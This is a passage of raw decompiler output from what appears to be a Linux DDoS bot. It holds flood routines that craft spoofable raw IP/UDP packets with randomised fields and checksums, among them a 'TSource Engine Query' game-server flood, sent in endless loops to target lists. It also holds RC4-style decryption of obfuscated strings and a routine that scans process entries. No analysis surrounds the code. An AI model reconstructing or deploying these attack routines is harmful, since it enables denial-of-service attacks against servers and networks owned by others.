              uVar31 = uVar32 << 0x11;
              uVar32 = uVar42 ^ local_6c ^ uVar32;
              uVar42 = uVar42 ^ local_6c ^ (uVar31 | uVar35 >> 0xf);
              DAT_0008686c = uVar25 ^ local_6c;
              DAT_00086868 = uVar9 ^ local_74;
              DAT_00086870 = local_70 ^ local_74 ^ uVar35;
              DAT_00086878 = local_70 ^ local_74 ^ uVar35 << 0x11;
              uVar31 = uVar41 + local_74 & 0xffff;
              uVar35 = DAT_00086870;
              uVar41 = DAT_00086880;
              DAT_00086874 = uVar32;
              DAT_0008687c = uVar42;
              DAT_00086884 = uVar38;
              local_74 = DAT_00086868;
              local_70 = DAT_00086878;
              local_6c = DAT_0008686c;
            }
            uVar3 = FUN_0005d1a8(uVar31);
            *puVar37 = uVar3;
            uVar31 = local_84;
            if (local_84 == 0) {
              uVar31 = uVar35 ^ uVar41;
              DAT_00086868 = uVar31 ^ local_74;
              DAT_00086878 = local_70 ^ local_74 ^ uVar35 << 0x11;
              DAT_00086870 = local_70 ^ local_74 ^ uVar35;
              uVar38 = uVar32 ^ uVar38;
              DAT_0008686c = uVar38 ^ local_6c;
              DAT_0008687c = uVar42 ^ local_6c ^ (uVar32 << 0x11 | uVar35 >> 0xf);
              DAT_00086874 = uVar42 ^ local_6c ^ uVar32;
              DAT_00086884 = uVar31 << 0xd | uVar38 >> 0x13;
              DAT_00086880 = uVar38 << 0xd | uVar31 >> 0x13;
              uVar31 = uVar41 + local_74 & 0xffff;
            }
            uVar4 = FUN_0005d1a8(uVar31);
            uVar31 = uVar27 + 8;
            puVar7[0xb] = uVar4;
            iVar6 = FUN_0005d1a8(uVar31 & 0xffff);
            puVar7[0xc] = (short)iVar6;
            puVar7[0xd] = 0;
            puVar7[5] = 0;
            iVar40 = FUN_0005d280(*puVar7);
            iVar10 = FUN_0005d280(puVar7[1]);
            iVar11 = FUN_0005d280(puVar7[2]);
            iVar12 = FUN_0005d280(puVar7[3]);
            iVar13 = FUN_0005d280(puVar7[4]);
            iVar14 = FUN_0005d280(puVar7[5]);
            iVar15 = FUN_0005d280(puVar7[6]);
            iVar16 = FUN_0005d280(puVar7[7]);
            iVar17 = FUN_0005d280(puVar7[8]);
            iVar18 = FUN_0005d280(puVar7[9]);
            uVar35 = iVar40 + iVar10 + iVar11 + iVar12 + iVar13 + iVar14 + iVar15 + iVar16 + iVar17
                     + iVar18;
            if (0xffff < uVar35) {
              do {
                uVar35 = (uVar35 >> 0x10) + (uVar35 & 0xffff);
              } while (uVar35 >> 0x10 != 0);
            }
            uVar41 = *(uint *)(puVar7 + 6);
            uVar35 = ~uVar35;
            iVar40 = 0;
            puVar7[5] = (short)uVar35;
            if (1 < (int)uVar31) {
              puVar28 = puVar37;
              if (uVar27 < 0xfffffffa) {
                auVar46 = ZEXT816(0);
                uVar35 = (uVar27 + 6 >> 1) + 1;
                uVar38 = uVar35 & 0xfffffffc;
                uVar31 = uVar31 + uVar38 * -2;
                uVar27 = uVar38;
                do {
                  uVar47 = *(undefined8 *)puVar28;
                  puVar28 = puVar28 + 4;
                  uVar27 = uVar27 - 4;
                  auVar46 = VectorAdd(auVar46,uVar47,2,1);
                } while (uVar27 != 0);
                uVar47 = VectorAdd(auVar46._0_8_,auVar46._8_8_,4);
                puVar37 = puVar37 + uVar38;
                iVar40 = (int)uVar47 + (int)((ulonglong)uVar47 >> 0x20);
                puVar28 = puVar37;
                if (uVar35 == uVar38) goto LAB_0004545c;
              }
              do {
                puVar37 = puVar28 + 1;
                uVar35 = uVar31 - 2;
                iVar40 = iVar40 + (uint)*puVar28;
                bVar45 = 3 < uVar31;
                uVar31 = uVar35;
                puVar28 = puVar37;
              } while (bVar45);
            }
LAB_0004545c:
            if (uVar31 == 1) {
              uVar35 = (uint)(byte)*puVar37;
            }
            if (uVar31 == 1) {
              iVar40 = iVar40 + uVar35;
            }
            iVar10 = FUN_0005d1a8(*(undefined1 *)((int)puVar7 + 9));
            uVar27 = iVar6 + (uVar41 >> 0x10) + (uVar41 & 0xffff) + (uVar23 >> 0x10) +
                     (uVar23 & 0xffff) + iVar40 + iVar10;
            if (0xffff < uVar27) {
              do {
                uVar27 = (uVar27 >> 0x10) + (uVar27 & 0xffff);
              } while (uVar27 >> 0x10 != 0);
            }
            puVar7[0xd] = ~(ushort)uVar27;
            uVar8 = FUN_0005d280(uVar8);
            FUN_0005d31c(iVar5,puVar7,uVar8,0,puVar34 + 2,0x10);
            if (!bVar1) {
              thunk_FUN_0005ae1c(iVar20);
            }
            iVar6 = *(int *)(param_1 + 0xc);
            iVar36 = iVar36 + 1;
          } while (iVar36 < iVar6);
        }
        if (iVar19 != 0) {
          FUN_000630b0();
          iVar6 = *(int *)(param_1 + 0xc);
        }
      } while( true );
    }
    FUN_00062d9c(iVar5);
  }
  FUN_0005a88c(0);
  FUN_00060528();
  software_interrupt(0);
  do {
    software_interrupt(0);
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_000454f0 @ 000454f0
// ---------------------------------------------------------

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

void FUN_000454f0(int param_1)

{
  undefined8 uVar1;
  undefined8 uVar2;
  ushort uVar3;
  undefined2 uVar4;
  int iVar5;
  int iVar6;
  int iVar7;
  undefined2 *puVar8;
  undefined4 uVar9;
  undefined8 *puVar10;
  int iVar11;
  int iVar12;
  int iVar13;
  int iVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  uint uVar19;
  uint *puVar20;
  uint uVar21;
  char *pcVar22;
  uint uVar23;
  byte bVar24;
  uint uVar25;
  uint uVar26;
  char *pcVar27;
  uint uVar28;
  uint uVar29;
  ushort *puVar30;
  ushort *puVar31;
  int iVar32;
  uint uVar33;
  int iVar34;
  int iVar35;
  uint uVar36;
  uint local_70;
  int local_6c;
  uint local_68;
  uint local_64;
  uint local_60;
  uint local_5c;
  uint local_58;
  uint local_54;
  int local_50;
  undefined4 local_3c;
  
  pcVar27 = *(char **)(param_1 + 0x18);
  if (pcVar27 == (char *)0x0) {
    uVar25 = 0x6987;
    uVar29 = 0;
    iVar32 = 0;
  }
  else {
    uVar25 = 0x6987;
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar32 = 0;
      pcVar22 = pcVar27;
      do {
        if (*pcVar22 == '\0') {
          if (*(undefined2 **)(pcVar27 + iVar32 * 0xc + 4) != (undefined2 *)0x0) {
            uVar25 = FUN_0005d280(**(undefined2 **)(pcVar27 + iVar32 * 0xc + 4));
          }
          break;
        }
        iVar32 = iVar32 + 1;
        pcVar22 = pcVar22 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar32);
    }
    iVar32 = 0;
    uVar29 = 0;
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar5 = 0;
      pcVar22 = pcVar27;
      do {
        if (*pcVar22 == '\x01') {
          uVar29 = 0;
          if (*(undefined2 **)(pcVar27 + iVar5 * 0xc + 4) != (undefined2 *)0x0) {
            uVar29 = FUN_0005d280(**(undefined2 **)(pcVar27 + iVar5 * 0xc + 4));
          }
          goto LAB_000455d4;
        }
        iVar5 = iVar5 + 1;
        pcVar22 = pcVar22 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar5);
      uVar29 = 0;
    }
LAB_000455d4:
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar5 = 0;
      pcVar22 = pcVar27;
      do {
        if (*pcVar22 == '\t') {
          iVar32 = 0;
          if (*(undefined4 **)(pcVar27 + iVar5 * 0xc + 4) != (undefined4 *)0x0) {
            iVar32 = FUN_0005d278(**(undefined4 **)(pcVar27 + iVar5 * 0xc + 4));
          }
          goto LAB_0004562c;
        }
        iVar5 = iVar5 + 1;
        pcVar22 = pcVar22 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar5);
      iVar32 = 0;
    }
  }
LAB_0004562c:
  iVar5 = FUN_0005aa20(*(undefined4 *)(param_1 + 0xc),4);
  if ((iVar5 != 0) && (iVar6 = FUN_0005d44c(2,3,0x11), iVar6 != -1)) {
    local_3c = 1;
    iVar7 = FUN_0005d34c(iVar6,0,3,&local_3c,4);
    if (iVar7 != -1) {
      iVar7 = *(int *)(param_1 + 0xc);
      uVar1 = s_TSource_Engine_00015554._4_8_;
      uVar2 = _DAT_00015550;
      if (0 < iVar7) {
        iVar35 = 0;
        iVar34 = 0;
        do {
          iVar7 = *(int *)(param_1 + 0x14);
          puVar8 = (undefined2 *)FUN_0005aa20(0x5e6,1);
          *(undefined2 **)(iVar5 + iVar34 * 4) = puVar8;
          FUN_00061140(puVar8 + 1,0,0x5e4);
          puVar8[4] = 0x1140;
          *puVar8 = 0x45;
          *(undefined4 *)(puVar8 + 8) = *(undefined4 *)(iVar7 + iVar35);
          puVar8[2] = (short)DAT_00086880 + (short)DAT_00086868;
          uVar33 = DAT_00086870 ^ DAT_00086880;
          uVar28 = DAT_00086874 ^ DAT_00086884;
          uVar19 = DAT_00086878 ^ DAT_00086868;
          DAT_00086878 = uVar19 ^ DAT_00086870 << 0x11;
          uVar23 = DAT_0008687c ^ DAT_0008686c;
          DAT_00086880 = uVar28 << 0xd | uVar33 >> 0x13;
          DAT_00086884 = uVar33 << 0xd | uVar28 >> 0x13;
          DAT_0008687c = uVar23 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
          DAT_00086868 = uVar33 ^ DAT_00086868;
          DAT_0008686c = uVar28 ^ DAT_0008686c;
          DAT_00086870 = uVar19 ^ DAT_00086870;
          DAT_00086874 = uVar23 ^ DAT_00086874;
          uVar9 = FUN_00051bac();
          *(undefined4 *)(puVar8 + 6) = uVar9;
          iVar35 = iVar35 + 0x18;
          iVar7 = *(int *)(param_1 + 0xc);
          iVar34 = iVar34 + 1;
          uVar1 = s_TSource_Engine_00015554._4_8_;
          uVar2 = _DAT_00015550;
        } while (iVar34 < iVar7);
      }
      do {
        if (0 < iVar7) {
          local_6c = 0;
          do {
            uVar19 = DAT_00086870 ^ DAT_00086880;
            local_60 = DAT_00086874 ^ DAT_00086884;
            local_5c = uVar19 << 0xd | local_60 >> 0x13;
            local_64 = local_60 << 0xd | uVar19 >> 0x13;
            local_54 = DAT_0008687c ^ DAT_0008686c ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
            uVar23 = DAT_0008687c ^ DAT_0008686c ^ DAT_00086874;
            puVar20 = (uint *)(*(int *)(param_1 + 0x14) + local_6c * 0x18);
            local_60 = local_60 ^ DAT_0008686c;
            uVar19 = uVar19 ^ DAT_00086868;
            local_58 = DAT_00086878 ^ DAT_00086868 ^ DAT_00086870 << 0x11;
            local_68 = DAT_00086878 ^ DAT_00086868 ^ DAT_00086870;
            puVar8 = *(undefined2 **)(iVar5 + local_6c * 4);
            puVar10 = (undefined8 *)(puVar8 + 0xe);
            switch(DAT_00086880 + DAT_00086868 & 3) {
            case 0:
              *puVar10 = uVar2;
              *(undefined8 *)(puVar8 + 0x12) = uVar1;
              *(undefined4 *)((int)puVar8 + 0x2b) = 0x656e69;
              local_50 = 0x13;
              break;
            case 1:
              *(undefined1 *)(puVar8 + 0x10) = 0x55;
              *(undefined4 *)puVar10 = 0xffffffff;
              *(uint *)((int)puVar8 + 0x21) = local_64 + uVar19;
              uVar33 = local_54 ^ local_60;
              local_54 = uVar33 ^ (uVar23 << 0x11 | local_68 >> 0xf);
              uVar28 = local_68 ^ local_64;
              uVar21 = uVar23 ^ local_5c;
              uVar23 = uVar33 ^ uVar23;
              local_5c = uVar28 << 0xd | uVar21 >> 0x13;
              local_60 = uVar21 ^ local_60;
              local_64 = uVar21 << 0xd | uVar28 >> 0x13;
              uVar33 = local_58 ^ uVar19;
              local_50 = 9;
              local_58 = uVar33 ^ local_68 << 0x11;
              local_68 = uVar33 ^ local_68;
              uVar19 = uVar28 ^ uVar19;
              break;
            case 2:
              *(undefined1 *)(puVar8 + 0x10) = 0x56;
              *(undefined4 *)puVar10 = 0xffffffff;
              *(uint *)((int)puVar8 + 0x21) = local_64 + uVar19;
              local_64 = local_68 ^ local_64;
              DAT_00086868 = local_64 ^ uVar19;
              uVar28 = uVar23 ^ local_5c;
              DAT_0008686c = uVar28 ^ local_60;
              DAT_00086874 = local_54 ^ local_60 ^ uVar23;
              DAT_00086870 = local_58 ^ uVar19 ^ local_68;
              local_54 = local_54 ^ local_60 ^ (uVar23 << 0x11 | local_68 >> 0xf);
              local_5c = local_64 << 0xd | uVar28 >> 0x13;
              local_64 = uVar28 << 0xd | local_64 >> 0x13;
              local_58 = local_58 ^ uVar19 ^ local_68 << 0x11;
              local_50 = 9;
              uVar19 = DAT_00086868;
              uVar23 = DAT_00086874;
              local_68 = DAT_00086870;
              local_60 = DAT_0008686c;
              break;
            case 3:
              *(undefined1 *)(puVar8 + 0x10) = 0x57;
              *(undefined4 *)puVar10 = 0xffffffff;
              local_50 = 9;
            }
            if ((char)puVar20[1] == ' ') {
              local_70 = *puVar20;
              uVar28 = uVar19;
            }
            else {
              bVar24 = 0x20 - (char)puVar20[1];
              uVar28 = FUN_0005d1a0(-1 << (uint)bVar24);
              uVar33 = puVar20[3];
              local_70 = FUN_0005d1a0(local_64 + uVar19 & ~(-1 << (uint)bVar24));
              local_70 = local_70 | uVar33 & uVar28;
              puVar20[3] = local_70;
              uVar33 = local_54 ^ local_60;
              *puVar20 = local_70;
              local_54 = uVar33 ^ (uVar23 << 0x11 | local_68 >> 0xf);
              uVar28 = local_68 ^ local_64;
              uVar21 = uVar23 ^ local_5c;
              uVar23 = uVar33 ^ uVar23;
              local_60 = uVar21 ^ local_60;
              local_5c = uVar28 << 0xd | uVar21 >> 0x13;
              local_64 = uVar21 << 0xd | uVar28 >> 0x13;
              uVar28 = uVar28 ^ uVar19;
              uVar19 = local_58 ^ uVar19;
              local_58 = uVar19 ^ local_68 << 0x11;
              local_68 = uVar19 ^ local_68;
            }
            *(uint *)(puVar8 + 8) = local_70;
            puVar8[2] = (short)local_64 + (short)uVar28;
            local_64 = local_68 ^ local_64;
            local_5c = uVar23 ^ local_5c;
            uVar33 = local_5c << 0xd | local_64 >> 0x13;
            uVar26 = local_64 << 0xd | local_5c >> 0x13;
            uVar21 = local_5c ^ local_60;
            local_64 = local_64 ^ uVar28;
            uVar36 = local_54 ^ local_60 ^ uVar23;
            local_5c = local_54 ^ local_60 ^ (uVar23 << 0x11 | local_68 >> 0xf);
            local_60 = local_58 ^ uVar28 ^ local_68 << 0x11;
            local_68 = local_58 ^ uVar28 ^ local_68;
            DAT_00086868 = local_64;
            DAT_0008686c = uVar21;
            DAT_00086870 = local_68;
            DAT_00086874 = uVar36;
            DAT_00086878 = local_60;
            DAT_0008687c = local_5c;
            DAT_00086880 = uVar33;
            DAT_00086884 = uVar26;
            uVar9 = FUN_0005d1a8(local_50 + 0x1c);
            puVar8[1] = (short)uVar9;
            uVar19 = uVar29;
            local_58 = uVar21;
            local_54 = uVar26;
            if (uVar29 == 0) {
              uVar23 = local_68 ^ uVar33;
              uVar26 = uVar36 ^ uVar26;
              DAT_00086880 = uVar26 << 0xd | uVar23 >> 0x13;
              DAT_00086884 = uVar23 << 0xd | uVar26 >> 0x13;
              uVar19 = uVar36 << 0x11;
              uVar36 = local_5c ^ uVar21 ^ uVar36;
              DAT_0008687c = local_5c ^ uVar21 ^ (uVar19 | local_68 >> 0xf);
              DAT_00086868 = uVar23 ^ local_64;
              DAT_0008686c = uVar26 ^ uVar21;
              DAT_00086878 = local_60 ^ local_64 ^ local_68 << 0x11;
              local_68 = local_60 ^ local_64 ^ local_68;
              uVar19 = uVar33 + local_64 & 0xffff;
              uVar33 = DAT_00086880;
              local_64 = DAT_00086868;
              DAT_00086870 = local_68;
              DAT_00086874 = uVar36;
              local_60 = DAT_00086878;
              local_5c = DAT_0008687c;
              local_58 = DAT_0008686c;
              local_54 = DAT_00086884;
            }
            uVar3 = FUN_0005d1a8(uVar19);
            puVar8[10] = uVar3;
            uVar19 = uVar25;
            if (uVar25 == 0) {
              uVar19 = local_68 ^ uVar33;
              DAT_00086878 = local_60 ^ local_64 ^ local_68 << 0x11;
              DAT_00086870 = local_60 ^ local_64 ^ local_68;
              DAT_00086868 = uVar19 ^ local_64;
              DAT_0008687c = local_5c ^ local_58 ^ (uVar36 << 0x11 | local_68 >> 0xf);
              DAT_00086874 = local_5c ^ local_58 ^ uVar36;
              uVar36 = uVar36 ^ local_54;
              DAT_0008686c = uVar36 ^ local_58;
              DAT_00086884 = uVar19 << 0xd | uVar36 >> 0x13;
              DAT_00086880 = uVar36 << 0xd | uVar19 >> 0x13;
              uVar19 = uVar33 + local_64 & 0xffff;
            }
            uVar4 = FUN_0005d1a8(uVar19);
            puVar8[0xb] = uVar4;
            iVar7 = FUN_0005d1a8(local_50 + 8);
            puVar8[0xc] = (short)iVar7;
            puVar8[0xd] = 0;
            puVar8[5] = 0;
            iVar34 = FUN_0005d280(*puVar8);
            iVar35 = FUN_0005d280(puVar8[1]);
            iVar11 = FUN_0005d280(puVar8[2]);
            iVar12 = FUN_0005d280(puVar8[3]);
            iVar13 = FUN_0005d280(puVar8[4]);
            iVar14 = FUN_0005d280(puVar8[5]);
            iVar15 = FUN_0005d280(puVar8[6]);
            iVar16 = FUN_0005d280(puVar8[7]);
            iVar17 = FUN_0005d280(puVar8[8]);
            iVar18 = FUN_0005d280(puVar8[9]);
            uVar19 = iVar34 + iVar35 + iVar11 + iVar12 + iVar13 + iVar14 + iVar15 + iVar16 + iVar17
                     + iVar18;
            if (0xffff < uVar19) {
              do {
                uVar19 = (uVar19 >> 0x10) + (uVar19 & 0xffff);
              } while (uVar19 >> 0x10 != 0);
            }
            puVar8[5] = ~(ushort)uVar19;
            uVar23 = *(uint *)(puVar8 + 6);
            iVar34 = 0;
            uVar19 = local_50 + 10;
            puVar30 = puVar8 + 10;
            do {
              uVar28 = uVar19;
              puVar31 = puVar30 + 1;
              iVar34 = iVar34 + (uint)*puVar30;
              uVar19 = uVar28 - 2;
              puVar30 = puVar31;
            } while (3 < uVar19);
            if (uVar28 == 5) {
              iVar34 = iVar34 + (uint)(byte)*puVar31;
            }
            iVar35 = FUN_0005d1a8(*(undefined1 *)((int)puVar8 + 9));
            uVar19 = iVar7 + (uVar23 >> 0x10) + (uVar23 & 0xffff) + (local_70 >> 0x10) +
                     (local_70 & 0xffff) + iVar34 + iVar35;
            if (0xffff < uVar19) {
              do {
                uVar19 = (uVar19 >> 0x10) + (uVar19 & 0xffff);
              } while (uVar19 >> 0x10 != 0);
            }
            puVar8[0xd] = ~(ushort)uVar19;
            uVar9 = FUN_0005d280(uVar9);
            FUN_0005d31c(iVar6,puVar8,uVar9,0,puVar20 + 2,0x10);
            iVar7 = *(int *)(param_1 + 0xc);
            local_6c = local_6c + 1;
          } while (local_6c < iVar7);
        }
        if (iVar32 != 0) {
          FUN_000630b0(iVar32);
          iVar7 = *(int *)(param_1 + 0xc);
        }
      } while( true );
    }
    FUN_00062d9c(iVar6);
  }
  FUN_0005a88c(0);
  FUN_00060528();
  software_interrupt(0);
  do {
    software_interrupt(0);
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_00045ef0 @ 00045ef0
// ---------------------------------------------------------

void FUN_00045ef0(undefined4 param_1,int param_2)

{
  short sVar1;
  byte bVar2;
  byte bVar3;
  uint uVar4;
  uint uVar5;
  undefined4 uVar6;
  int iVar7;
  uint uVar8;
  int iVar9;
  byte bVar10;
  char cVar11;
  uint uVar12;
  byte *pbVar13;
  undefined1 auStack_438 [512];
  undefined1 auStack_238 [272];
  byte abStack_128 [260];
  
  FUN_00061140(auStack_438,0,0x200);
  iVar7 = DAT_000867ec;
  if (*(char *)(DAT_000867ec + 0x86) != '\0') {
    FUN_00039a00(auStack_238);
    uVar12 = (uint)*(ushort *)(iVar7 + 0x84);
    pbVar13 = *(byte **)(iVar7 + 0x80);
    FUN_00036ed0(abStack_128,auStack_238,0x100);
    if (uVar12 != 0) {
      iVar9 = 0;
      bVar10 = 0;
      cVar11 = '\0';
      uVar4 = 1;
      do {
        iVar9 = (iVar9 + 1) % 0x100;
        bVar2 = abStack_128[iVar9];
        bVar10 = bVar2 + bVar10;
        sVar1 = (short)iVar9 + (ushort)bVar10;
        sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
        bVar3 = abStack_128[sVar1];
        abStack_128[iVar9] = abStack_128[bVar10];
        cVar11 = bVar3 + cVar11;
        abStack_128[bVar10] = bVar2;
        uVar5 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar4) {
          uVar5 = uVar4 >> 0x1f | uVar4 << 1;
        }
        uVar4 = uVar5;
        uVar12 = uVar12 - 1;
        uVar5 = abStack_128
                [(uint)abStack_128[(byte)(cVar11 + bVar10)] + (uint)abStack_128[sVar1] & 0xff] ^
                uVar4;
        uVar8 = uVar5 & 0xff;
        *pbVar13 = *pbVar13 ^ (byte)(uVar8 >> 4) ^ ((byte)(uVar5 << 3) | (byte)(uVar8 >> 5));
        pbVar13 = pbVar13 + 1;
      } while (uVar12 != 0);
    }
    *(undefined1 *)(iVar7 + 0x86) = 0;
  }
  uVar6 = FUN_000615fc(auStack_438,*(undefined4 *)(iVar7 + 0x80));
  FUN_00061248(uVar6,param_1);
  if (*(char *)(iVar7 + 0xc6) != '\0') {
    FUN_00039a00(auStack_238);
    uVar12 = (uint)*(ushort *)(iVar7 + 0xc4);
    pbVar13 = *(byte **)(iVar7 + 0xc0);
    FUN_00036ed0(abStack_128,auStack_238,0x100);
    if (uVar12 != 0) {
      iVar9 = 0;
      bVar10 = 0;
      cVar11 = '\0';
      uVar4 = 1;
      do {
        iVar9 = (iVar9 + 1) % 0x100;
        bVar2 = abStack_128[iVar9];
        bVar10 = bVar2 + bVar10;
        sVar1 = (short)iVar9 + (ushort)bVar10;
        sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
        bVar3 = abStack_128[sVar1];
        abStack_128[iVar9] = abStack_128[bVar10];
        cVar11 = bVar3 + cVar11;
        abStack_128[bVar10] = bVar2;
        uVar5 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar4) {
          uVar5 = uVar4 >> 0x1f | uVar4 << 1;
        }
        uVar4 = uVar5;
        uVar12 = uVar12 - 1;
        uVar5 = abStack_128
                [(uint)abStack_128[(byte)(cVar11 + bVar10)] + (uint)abStack_128[sVar1] & 0xff] ^
                uVar4;
        uVar8 = uVar5 & 0xff;
        *pbVar13 = *pbVar13 ^ (byte)(uVar8 >> 4) ^ ((byte)(uVar5 << 3) | (byte)(uVar8 >> 5));
        pbVar13 = pbVar13 + 1;
      } while (uVar12 != 0);
    }
    *(undefined1 *)(iVar7 + 0xc6) = 0;
  }
  FUN_00061248(auStack_438,*(undefined4 *)(iVar7 + 0xc0));
  iVar7 = FUN_000617fc();
  auStack_438[iVar7] = 0;
  iVar7 = FUN_0005a914(auStack_438);
  if (iVar7 != -1) {
    uVar6 = FUN_00062fdc(iVar7,param_2 + 0x2010,0x1000);
    *(undefined4 *)(param_2 + 0x200c) = uVar6;
    FUN_00062d9c(iVar7);
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_000461b4 @ 000461b4
// ---------------------------------------------------------

void FUN_000461b4(void)

{
  short sVar1;
  byte bVar2;
  byte bVar3;
  uint uVar4;
  int iVar5;
  int *piVar6;
  int iVar7;
  int iVar8;
  undefined4 uVar9;
  undefined4 *puVar10;
  byte bVar11;
  char cVar12;
  undefined1 *puVar13;
  int iVar14;
  undefined2 *puVar15;
  bool bVar16;
  uint uVar17;
  undefined2 *puVar18;
  uint uVar19;
  uint uVar20;
  byte *pbVar21;
  byte *pbVar22;
  undefined8 uVar23;
  int local_3848;
  int local_3844;
  uint local_3840;
  undefined1 auStack_383c [4096];
  undefined1 auStack_283c [4096];
  uint local_183c;
  undefined1 local_1838 [4096];
  undefined1 auStack_838 [512];
  undefined2 local_638;
  byte abStack_438 [512];
  byte abStack_238 [272];
  byte abStack_128 [260];
  
  iVar14 = (int)DAT_000867f0;
  if (DAT_000867f0 != (int *)0x0) {
    do {
      iVar14 = *(int *)(iVar14 + 4);
      thunk_FUN_0005ae1c();
    } while (iVar14 != 0);
  }
  DAT_000867f0 = (int *)0x0;
  uVar23 = FUN_00062d38();
  puVar15 = DAT_000867ec;
  DAT_0008684c = (undefined4)((ulonglong)uVar23 >> 0x20);
  DAT_00086848 = (undefined4)uVar23;
  if (*(char *)(DAT_000867ec + 0x43) != '\0') {
    FUN_00039a00(&local_3848);
    uVar20 = (uint)(ushort)puVar15[0x42];
    pbVar22 = *(byte **)(puVar15 + 0x40);
    FUN_00036ed0(abStack_438,&local_3848,0x100);
    if (uVar20 != 0) {
      iVar14 = 0;
      bVar11 = 0;
      cVar12 = '\0';
      uVar4 = 1;
      do {
        uVar17 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
        iVar14 = (iVar14 + 1) % 0x100;
        bVar2 = abStack_438[iVar14];
        bVar11 = bVar2 + bVar11;
        sVar1 = (short)iVar14 + (ushort)bVar11;
        sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
        bVar3 = abStack_438[sVar1];
        abStack_438[iVar14] = abStack_438[bVar11];
        cVar12 = bVar3 + cVar12;
        abStack_438[bVar11] = bVar2;
        if (-1 < (int)uVar4) {
          uVar17 = uVar4 >> 0x1f | uVar4 << 1;
        }
        uVar20 = uVar20 - 1;
        uVar4 = abStack_438
                [(uint)abStack_438[(byte)(cVar12 + bVar11)] + (uint)abStack_438[sVar1] & 0xff] ^
                uVar17;
        uVar19 = uVar4 & 0xff;
        *pbVar22 = *pbVar22 ^ (byte)(uVar19 >> 4) ^ ((byte)(uVar4 << 3) | (byte)(uVar19 >> 5));
        uVar4 = uVar17;
        pbVar22 = pbVar22 + 1;
      } while (uVar20 != 0);
    }
    *(undefined1 *)(puVar15 + 0x43) = 0;
    uVar23 = CONCAT44(DAT_0008684c,DAT_00086848);
  }
  DAT_0008684c = (undefined4)((ulonglong)uVar23 >> 0x20);
  DAT_00086848 = (undefined4)uVar23;
  iVar14 = FUN_0005a2d0(*(undefined4 *)(puVar15 + 0x40));
  if (iVar14 != 0) {
LAB_0004639c:
    iVar5 = FUN_0005a320(iVar14);
    if (iVar5 != 0) {
      pbVar22 = (byte *)(iVar5 + 0x13);
      if (*pbVar22 - 0x30 < 10) {
        iVar5 = FUN_00060830(pbVar22);
        for (piVar6 = DAT_000867f0; piVar6 != (int *)0x0; piVar6 = (int *)piVar6[1]) {
          if (*piVar6 == iVar5) goto LAB_0004639c;
        }
        FUN_00061140(&local_3848,0,0x3010);
        iVar7 = FUN_00046f10(pbVar22,&local_3848);
        if ((iVar7 != 0) && (iVar7 = FUN_000615bc(auStack_383c,&DAT_00086230), iVar7 != 0)) {
          if ((local_3840 & 2) != 0) {
            local_3844 = local_3844 + 1;
          }
          if ((local_3840 & 4) != 0) {
            local_3844 = local_3844 + 1;
          }
          if ((local_3840 & 1) != 0) {
            local_3844 = local_3844 + 1;
          }
          iVar8 = FUN_00062ea4();
          iVar7 = iVar8;
          if (iVar8 == 0) {
            iVar7 = local_3848;
          }
          if (iVar8 == 0 && iVar7 == 1) {
            uVar9 = FUN_000617fc(&DAT_0008422c);
            iVar7 = FUN_000618b4(auStack_283c,&DAT_0008422c,uVar9);
            if (iVar7 != 0) {
              local_3844 = local_3844 + 1;
            }
          }
          FUN_00061140((int)&local_638 + 1,0,0x1ff);
          FUN_00061140(auStack_838,0,0x200);
          FUN_00061140(abStack_438,0,0x200);
          puVar15 = DAT_000867ec;
          if (*(char *)(DAT_000867ec + 0x43) != '\0') {
            FUN_00039a00(abStack_238);
            uVar20 = (uint)(ushort)puVar15[0x42];
            pbVar21 = *(byte **)(puVar15 + 0x40);
            FUN_00036ed0(abStack_128,abStack_238,0x100);
            if (uVar20 != 0) {
              iVar7 = 0;
              bVar11 = 0;
              cVar12 = '\0';
              uVar4 = 1;
              do {
                uVar17 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
                iVar7 = (iVar7 + 1) % 0x100;
                bVar2 = abStack_128[iVar7];
                bVar11 = bVar2 + bVar11;
                sVar1 = (short)iVar7 + (ushort)bVar11;
                sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
                bVar3 = abStack_128[sVar1];
                abStack_128[iVar7] = abStack_128[bVar11];
                cVar12 = bVar3 + cVar12;
                abStack_128[bVar11] = bVar2;
                if (-1 < (int)uVar4) {
                  uVar17 = uVar4 >> 0x1f | uVar4 << 1;
                }
                uVar20 = uVar20 - 1;
                uVar19 = abStack_128
                         [(uint)abStack_128[(byte)(cVar12 + bVar11)] + (uint)abStack_128[sVar1] &
                          0xff] ^ uVar17;
                uVar4 = uVar19 & 0xff;
                *pbVar21 = *pbVar21 ^ (byte)(uVar4 >> 4) ^
                           ((byte)(uVar19 << 3) | (byte)(uVar4 >> 5));
                pbVar21 = pbVar21 + 1;
                uVar4 = uVar17;
              } while (uVar20 != 0);
            }
            *(undefined1 *)(puVar15 + 0x43) = 0;
          }
          uVar9 = FUN_000615fc(abStack_438,*(undefined4 *)(puVar15 + 0x40));
          FUN_00061248(uVar9,pbVar22);
          if (*(char *)(puVar15 + 0x77) != '\0') {
            FUN_00039a00(abStack_238);
            uVar20 = (uint)(ushort)puVar15[0x76];
            pbVar21 = *(byte **)(puVar15 + 0x74);
            FUN_00036ed0(abStack_128,abStack_238,0x100);
            if (uVar20 != 0) {
              iVar7 = 0;
              bVar11 = 0;
              cVar12 = '\0';
              uVar4 = 1;
